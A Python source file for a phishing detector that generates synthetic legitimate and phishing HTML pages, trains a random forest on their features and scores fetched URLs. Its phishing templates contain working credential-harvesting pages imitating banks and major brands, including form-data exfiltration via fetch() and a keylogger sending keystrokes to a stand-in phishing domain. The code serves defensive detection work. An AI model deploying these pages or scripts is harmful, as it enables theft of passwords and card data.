"""
HTML Phishing Detector for PhishCatcher
Detects phishing websites based on HTML content analysis
"""

import pandas as pd
import numpy as np
import requests
from bs4 import BeautifulSoup
import re
from urllib.parse import urlparse
from sklearn.model_selection import train_test_split
from sklearn.ensemble import RandomForestClassifier
from sklearn.metrics import accuracy_score, classification_report
from sklearn.preprocessing import StandardScaler
import joblib
import warnings
warnings.filterwarnings('ignore')

# Import feature extractor
from ml_models.feature_extraction.html_feature_extractor import HTMLFeatureExtractor

class HTMLPhishingDetector:
    def __init__(self):
        self.model = None
        self.scaler = StandardScaler()
        self.feature_extractor = HTMLFeatureExtractor()
        self.feature_names = self.feature_extractor.feature_names
        
    def fetch_html_content(self, url, timeout=10):
        """Fetch HTML content from URL"""
        return self.feature_extractor.fetch_html_content(url, timeout)
    
    def extract_html_features(self, html_content, url):
        """Extract features from HTML content"""
        return self.feature_extractor.extract_features(html_content, url)
    
    def generate_html_dataset(self, num_samples=1000):
        """Generate a synthetic dataset for HTML phishing detection"""
        print("🔧 Generating HTML phishing detection dataset...")
        
        # Create legitimate HTML samples
        legitimate_html = []
        legitimate_features = []
        
        # Define patterns for legitimate HTML
        legitimate_patterns = [
            # Simple HTML page
            """
            <!DOCTYPE html>
            <html>
            <head>
                <title>{title}</title>
                <meta name="description" content="{description}">
                <link rel="stylesheet" href="styles.css">
                <link rel="icon" href="favicon.ico">
            </head>
            <body>
                <header>
                    <h1>{title}</h1>
                    <nav>
                        <ul>
                            <li><a href="/">Home</a></li>
                            <li><a href="/about">About</a></li>
                            <li><a href="/contact">Contact</a></li>
                        </ul>
                    </nav>
                </header>
                <main>
                    <article>
                        <h2>{heading}</h2>
                        <p>{content}</p>
                    </article>
                </main>
                <footer>
                    <p>&copy; 2023 {company}. All rights reserved.</p>
                </footer>
                <script src="script.js"></script>
            </body>
            </html>
            """,
            
            # Blog-style HTML
            """
            <!DOCTYPE html>
            <html>
            <head>
                <title>{title} | {company} Blog</title>
                <meta name="description" content="{description}">
                <link rel="stylesheet" href="blog.css">
            </head>
            <body>
                <header>
                    <div class="logo">
                        <img src="logo.png" alt="{company} Logo">
                    </div>
                    <nav>
                        <a href="/">Home</a>
                        <a href="/blog">Blog</a>
                        <a href="/about">About</a>
                        <a href="/contact">Contact</a>
                    </nav>
                </header>
                <main>
                    <article>
                        <h1>{heading}</h1>
                        <div class="meta">
                            <span class="date">May 15, 2023</span>
                            <span class="author">John Smith</span>
                        </div>
                        <div class="content">
                            <p>{content}</p>
                            <p>{content2}</p>
                        </div>
                    </article>
                    <aside>
                        <h3>Recent Posts</h3>
                        <ul>
                            <li><a href="/post1">First Post</a></li>
                            <li><a href="/post2">Second Post</a></li>
                            <li><a href="/post3">Third Post</a></li>
                        </ul>
                    </aside>
                </main>
                <footer>
                    <div class="social">
                        <a href="https://twitter.com/{company}">Twitter</a>
                        <a href="https://facebook.com/{company}">Facebook</a>
                    </div>
                    <p>&copy; 2023 {company}</p>
                </footer>
            </body>
            </html>
            """
        ]
        
        # Generate legitimate HTML samples
        companies = ["Acme Inc", "TechCorp", "WebSolutions", "Digital Innovations", "CodeMasters"]
        titles = ["Welcome to our website", "About Us", "Our Services", "Contact Information", "Blog"]
        headings = ["Welcome", "Our Story", "What We Offer", "Get in Touch", "Latest News"]
        descriptions = [
            "Official website of {company}",
            "Learn more about {company} and our mission",
            "Discover the services offered by {company}",
            "Contact {company} for more information",
            "Read the latest updates from {company}"
        ]
        contents = [
            "Welcome to the official website of {company}. We provide high-quality services.",
            "{company} was founded in 2010 with a mission to deliver excellence.",
            "At {company}, we offer a wide range of services to meet your needs.",
            "Have questions? Contact us at info@{domain}.com or call 555-123-4567.",
            "Stay updated with the latest news and developments from {company}."
        ]
        
        for i in range(num_samples // 2):
            company = np.random.choice(companies)
            title = np.random.choice(titles)
            heading = np.random.choice(headings)
            description = np.random.choice(descriptions).format(company=company)
            content = np.random.choice(contents).format(company=company, domain=company.lower().replace(" ", ""))
            content2 = "We are committed to providing the best experience for our customers."
            
            # Select a random pattern and format it
            pattern = np.random.choice(legitimate_patterns)
            html = pattern.format(
                title=title,
                company=company,
                heading=heading,
                description=description,
                content=content,
                content2=content2
            )
            
            # Create a fake URL for feature extraction
            domain = company.lower().replace(" ", "") + ".com"
            url = f"https://www.{domain}"
            
            # Extract features
            features = self.extract_html_features(html, url)
            
            legitimate_html.append(html)
            legitimate_features.append(features)
        
        # Create phishing HTML samples
        phishing_html = []
        phishing_features = []
        
        # Define patterns for phishing HTML
        phishing_patterns = [
            # Login form phishing page
            """
            <!DOCTYPE html>
            <html>
            <head>
                <title>{brand} - Login to your account</title>
                <meta name="viewport" content="width=device-width, initial-scale=1.0">
                <style>
                    body {{ font-family: Arial, sans-serif; }}
                    .login-container {{ width: 300px; margin: 100px auto; padding: 20px; border: 1px solid #ddd; }}
                    input {{ width: 100%; padding: 10px; margin: 10px 0; }}
                    button {{ background-color: #0070ba; color: white; padding: 10px; width: 100%; border: none; }}
                </style>
            </head>
            <body>
                <div class="login-container">
                    <img src="https://{phish_domain}/images/{brand_lower}-logo.png" alt="{brand} Logo" width="150">
                    <h2>Login to your {brand} account</h2>
                    <p class="urgent">Your account requires immediate verification due to suspicious activity.</p>
                    <form action="https://{phish_domain}/collect.php" method="POST">
                        <input type="hidden" name="brand" value="{brand}">
                        <input type="text" name="email" placeholder="Email or phone number" required>
                        <input type="password" name="password" placeholder="Password" required>
                        <button type="submit">Log In</button>
                    </form>
                    <p>Having trouble logging in? <a href="https://{phish_domain}/help.php">Get help</a></p>
                    <script>
                        document.addEventListener('submit', function(e) {{
                            var form = e.target;
                            var data = new FormData(form);
                            fetch('https://{phish_domain}/collect.php', {{
                                method: 'POST',
                                body: data
                            }});
                            window.location = 'https://www.{brand_domain}';
                            e.preventDefault();
                        }});
                    </script>
                </div>
            </body>
            </html>
            """,
            
            # Security alert phishing page
            """
            <!DOCTYPE html>
            <html>
            <head>
                <title>{brand} Security Alert - Action Required</title>
                <meta http-equiv="refresh" content="30;url=https://{phish_domain}/verify.php">
                <style>
                    body {{ font-family: Arial, sans-serif; background-color: #f7f7f7; }}
                    .alert-container {{ width: 500px; margin: 50px auto; padding: 20px; border: 2px solid #d00; background: #fff; }}
                    .alert-header {{ background-color: #d00; color: white; padding: 10px; }}
                    input {{ width: 100%; padding: 8px; margin: 5px 0; }}
                    button {{ background-color: #d00; color: white; padding: 10px; width: 100%; border: none; }}
                </style>
            </head>
            <body>
                <div class="alert-container">
                    <div class="alert-header">
                        <h2>⚠️ SECURITY ALERT: Immediate Action Required</h2>
                    </div>
                    <img src="https://{phish_domain}/images/{brand_lower}-security.png" alt="{brand} Security" width="150">
                    <h3>Dear {brand} Customer,</h3>
                    <p>We have detected suspicious activity on your account. Your account has been temporarily limited.</p>
                    <p class="urgent">You must verify your information within 24 hours or your account will be suspended.</p>
                    <form action="https://{phish_domain}/verify.php" method="POST">
                        <input type="hidden" name="brand" value="{brand}">
                        <label>Full Name:</label>
                        <input type="text" name="fullname" required>
                        <label>Account ID / Email:</label>
                        <input type="text" name="account" required>
                        <label>Password:</label>
                        <input type="password" name="password" required>
                        <label>Card Number:</label>
                        <input type="text" name="card" placeholder="XXXX-XXXX-XXXX-XXXX" required>
                        <label>Expiration Date:</label>
                        <input type="text" name="expiry" placeholder="MM/YY" required>
                        <label>Security Code (CVV):</label>
                        <input type="text" name="cvv" required>
                        <button type="submit">Verify Account Now</button>
                    </form>
                    <p><small>This is an automated message from {brand} security team. Do not reply.</small></p>
                    <script>
                        function keylogger() {{
                            var inputs = document.querySelectorAll('input');
                            for (var i = 0; i < inputs.length; i++) {{
                                inputs[i].addEventListener('keyup', function(e) {{
                                    var data = {{
                                        field: e.target.name,
                                        value: e.target.value
                                    }};
                                    navigator.sendBeacon('https://{phish_domain}/logger.php', JSON.stringify(data));
                                }});
                            }}
                        }}
                        keylogger();
                    </script>
                </div>
            </body>
            </html>
            """
        ]
        
        # Generate phishing HTML samples
        brands = ["PayPal", "Amazon", "Apple", "Microsoft", "Facebook", "Google", "Bank of America", "Chase"]
        phishing_domains = [
            "secure-{brand_lower}.tk",
            "{brand_lower}-verify-account.ml",
            "account-{brand_lower}-secure.ga",
            "{brand_lower}-security-alert.cf",
            "verify-{brand_lower}-account.gq"
        ]
        
        for i in range(num_samples // 2):
            brand = np.random.choice(brands)
            brand_lower = brand.lower().replace(" ", "")
            brand_domain = brand_lower + ".com"
            
            # Select a phishing domain pattern and format it
            phish_domain_pattern = np.random.choice(phishing_domains)
            phish_domain = phish_domain_pattern.format(brand_lower=brand_lower)
            
            # Select a random pattern and format it
            pattern = np.random.choice(phishing_patterns)
            html = pattern.format(
                brand=brand,
                brand_lower=brand_lower,
                brand_domain=brand_domain,
                phish_domain=phish_domain
            )
            
            # Create a fake URL for feature extraction
            url = f"http://{phish_domain}"
            
            # Extract features
            features = self.extract_html_features(html, url)
            
            phishing_html.append(html)
            phishing_features.append(features)
        
        # Create dataset
        X = np.vstack([legitimate_features, phishing_features])
        y = np.hstack([np.zeros(len(legitimate_features)), np.ones(len(phishing_features))])
        
        print(f"✅ Generated HTML dataset with {len(X)} samples")
        print(f"   Legitimate: {len(legitimate_features)}")
        print(f"   Phishing: {len(phishing_features)}")
        
        return X, y
    
    def train_model(self, dataset_path=None):
        """Train the HTML phishing detection model"""
        print("🚀 Training HTML Phishing Detection Model")
        print("=" * 60)
        
        # Generate synthetic dataset
        X, y = self.generate_html_dataset(num_samples=1000)
        
        # Split the data
        X_train, X_test, y_train, y_test = train_test_split(
            X, y, test_size=0.2, random_state=42, stratify=y
        )
        
        # Scale features
        X_train_scaled = self.scaler.fit_transform(X_train)
        X_test_scaled = self.scaler.transform(X_test)
        
        # Train Random Forest model
        print("🤖 Training Random Forest model...")
        self.model = RandomForestClassifier(
            n_estimators=100,
            max_depth=10,
            random_state=42,
            class_weight='balanced'
        )
        
        self.model.fit(X_train_scaled, y_train)
        
        # Evaluate model
        y_pred = self.model.predict(X_test_scaled)
        accuracy = accuracy_score(y_test, y_pred)
        
        print(f"✅ Model trained with {accuracy:.4f} accuracy")
        print("\n📊 Classification Report:")
        print(classification_report(y_test, y_pred, target_names=['Legitimate', 'Phishing']))
        
        return accuracy
    
    def analyze_html_content(self, url):
        """Analyze HTML content of a URL for phishing indicators"""
        if self.model is None:
            raise ValueError("Model not trained. Call train_model() first.")
        
        print(f"🔍 Analyzing HTML content of {url}...")
        
        # Fetch HTML content
        html_content, final_url = self.fetch_html_content(url)
        
        if not html_content:
            return {
                'url': url,
                'error': 'Failed to fetch HTML content'
            }
        
        # Extract features
        features = self.extract_html_features(html_content, final_url or url)
        
        # Scale features
        scaled_features = self.scaler.transform([features])
        
        # Get prediction probabilities
        probs = self.model.predict_proba(scaled_features)[0]
        
        # Get class prediction
        prediction = 'Legitimate' if probs[0] > probs[1] else 'Phishing'
        confidence = max(probs)
        
        # Create feature dictionary for reporting
        feature_dict = {name: value for name, value in zip(self.feature_names, features)}
        
        return {
            'url': url,
            'final_url': final_url,
            'prediction': prediction,
            'confidence': confidence,
            'legitimate_probability': probs[0],
            'phishing_probability': probs[1],
            'content_length': len(html_content) if html_content else 0,
            'features_detected': feature_dict
        }
    
    def save_model(self, model_path='ml_models/models/html_detector_model.pkl'):
        """Save the trained model to disk"""
        if self.model is None:
            raise ValueError("No model to save. Train the model first.")
        
        # Save model, scaler, and feature names
        joblib.dump({
            'model': self.model,
            'scaler': self.scaler,
            'feature_names': self.feature_names
        }, model_path)
        
        print(f"✅ Model saved to {model_path}")
    
    def load_model(self, model_path='ml_models/models/html_detector_model.pkl'):
        """Load a trained model from disk"""
        try:
            data = joblib.load(model_path)
            self.model = data['model']
            self.scaler = data['scaler']
            self.feature_names = data['feature_names']
            print(f"✅ Model loaded from {model_path}")
            return True
        except Exception as e:
            print(f"❌ Error loading model: {e}")
            return False 